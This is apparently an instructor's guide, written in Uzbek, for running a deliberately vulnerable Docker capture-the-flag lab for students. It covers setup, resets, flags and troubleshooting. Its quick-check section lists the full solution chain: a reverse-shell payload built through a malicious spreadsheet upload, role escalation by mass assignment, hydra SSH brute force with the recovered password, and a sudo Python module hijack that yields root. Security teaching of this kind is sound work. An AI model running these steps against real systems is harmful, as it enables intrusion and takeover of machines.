# AETHER — Mentor qo'llanmasi (siz uchun)

Labni qanday ishga tushirish, boshqarish, o'quvchilarga berish va tekshirish.

---

## 1. Ishga tushirish / to'xtatish

```bash
cd ~/aether-lab

docker compose up -d --build     # birinchi marta (qurib + ishga tushiradi)
docker compose up -d             # keyingi safar (shunchaki yoqish)
docker compose down              # to'xtatish
docker compose restart           # qayta yuklash (holatni tozalaydi)
```

Sayt: **http://localhost:8080**
Boshqa mashinadan kirish uchun: `http://<SIZNING_IP>:8080` (port 8080 ochiq bo'lsin).

Holatni ko'rish / loglar:
```bash
docker ps --filter name=aether-lab
docker logs -f aether-lab
```

---

## 2. Reset (muhim!)

Foothold `Object.prototype` ni ifloslantiradi va privesc `/tmp/rootbash` (suid) qoldiradi.
Bitta o'quvchi yechgandan keyin **keyingi o'quvchiga toza holat** bering:

```bash
docker compose restart          # eng oson: hamma narsani tiklaydi
```

Har bir o'quvchiga alohida nusxa kerak bo'lsa — pastda 5-bo'limga qarang.

---

## 3. Flaglar

| Flag | Fayl (konteyner ichida) | Manba (repo) |
|---|---|---|
| user | `/home/web/user.txt` | `flags/user.txt` |
| root | `/root/root.txt` | `flags/root.txt` |

**Flagni o'zgartirish** (har bir o'quvchiga boshqa flag bersangiz — ko'chirishga qarshi):
```bash
# flags/user.txt va flags/root.txt ni tahrirlang, keyin:
docker compose up -d --build
```
> Diqqat: `user.txt` ichidagi "ops handover note" — privesc uchun ishora. Uni o'chirsangiz
> privesc juda qiyinlashadi. Flag qatorinigina o'zgartiring, izohni qoldiring.

---

## 4. Tez tekshirish (lab ishlayaptimi?)

Avtomatik "solver" bilan 1 daqiqada ikkala flagni ham oladi:

```bash
# A. foothold (RCE isboti) — run.sh rolni (mass-assignment) avtomat ko'taradi
cd ~/aether-lab/exploit
python3 make_xlsx.py 127.0.0.1 4444     # (B dagi listener uchun) yoki --cmd "..."
bash run.sh http://localhost:8080       # register→login→analyst→upload (blind)

# B. STAGE 1 — to'liq foothold (reverse shell)
#   1-terminal:  nc -lvnp 4444
python3 make_xlsx.py <SIZNING_IP> 4444
bash run.sh http://localhost:8080        # → web shell → cat /home/web/user.txt

# C. STAGE 2 — lateral (SSH + hydra)
bash stage2_hydra.sh <TARGET> 2222       # → Str4tusCloud729
ssh -p 2222 nsaidov@<TARGET>             # parol: Str4tusCloud729

# D. STAGE 3 — root (sudo python module hijack), nsaidov sifatida:
cp stage3_plugin.py /opt/aether/plugins/aether_plugin.py
sudo /usr/bin/python3 /usr/local/sbin/maintenance.py   # → root parol
su root                                                # → cat /root/root.txt
```

Agar `make_xlsx.py` xato bersa: `pip install openpyxl`. Hydra Kali'da bor.

---

## 5. Bir nechta o'quvchiga tarqatish

**Variant A — har biriga alohida port (bitta mashinada):**
```bash
# docker-compose.yml dagi "8080:3000" ni nusxalab har biriga: 8081:3000, 8082:3000 ...
# yoki tez usul:
docker run -d --name aether-s1 -p 8081:3000 -p 2201:22 aether-lab-aether
docker run -d --name aether-s2 -p 8082:3000 -p 2202:22 aether-lab-aether
```
(Har biriga web + ssh porti: s1 → 8081/2201, s2 → 8082/2202 ...)
Har bir konteyner mustaqil — bittasi buzilsa boshqasiga ta'sir qilmaydi.

**Variant B — image'ni eksport qilib boshqa mashinaga olib o'tish:**
```bash
docker save aether-lab-aether | gzip > aether-lab.tar.gz   # chiqarish
# boshqa mashinada:
docker load < aether-lab.tar.gz
docker run -d -p 8080:3000 aether-lab-aether
```

**Variant C — MahadSec/HTB uslubidagi lab platformangizga:** `~/aether-lab` papkasini
butunligicha bering; `docker compose up -d --build` yetarli. Har bir o'quvchiga
alohida konteyner + reset siyosati qo'llang.

> O'quvchilarga **faqat** `http://IP:8080` manzilini bering. `exploit/`, `WALKTHROUGH.md`
> va `flags/` ni bermang (ular `.dockerignore` orqali image'ga ham tushmaydi).

---

## 6. Yechim va o'rgatiladigan mavzular

- To'liq yechim: **`WALKTHROUGH.md`** (foothold + privesc + himoya, qadamba-qadam).
- O'quvchiga beriladigan topshiriq: **`TOPSHIRIQ.md`** (spoilersiz).
- Darsda urg'u beriladigan mavzular:
  1. **Mass assignment** (CWE-915) — rol ko'tarish.
  2. **Prototype Pollution → EJS RCE** (blind, OOB shell).
  3. **Lateral movement** — info leak + **hydra** SSH brute.
  4. **sudo + Python module hijack** → root parolни o'qish.

---

## 7. Nosozliklar (troubleshooting)

| Alomat | Sabab / yechim |
|---|---|
| Sayt ochilmayapti | `docker ps` bilan tekshiring; `docker logs aether-lab`; port band bo'lsa compose'da portni o'zgartiring |
| Foothold ishlamayapti | Versiyalar pinned bo'lishi shart: `ejs@3.1.9`, `exceljs@4.4.0` (o'zgartirmang) |
| Import 403 beradi | Avval analyst bo'ling: `PUT /api/settings {"role":"analyst"}` (run.sh buni avtomat qiladi) |
| SSH ulanmayapti | Port **2222** (`-p 2222`); parol `Str4tusCloud729`; hydra sekin bo'lsa `-t 4` |
| Privesc ishlamadi | `/opt/aether/plugins/aether_plugin.py` nsaidov (ops) tomonidan yozilsin; `sudo -l` qoidani ko'rsatsin |
| Holat "iflos" | `docker compose restart` |
| Flag ko'chirilyapti | Har o'quvchiga boshqa flag (3-bo'lim) + alohida konteyner (5-bo'lim) |

---

## 8. Xavfsizlik eslatmasi

Bu **ataylab zaif** mashina. Faqat izolyatsiya qilingan lab tarmog'ida ishlating,
hech qachon ochiq internetga chiqarmang (8080 ni tashqariga ochmang). Ishdan keyin:
`docker compose down`.
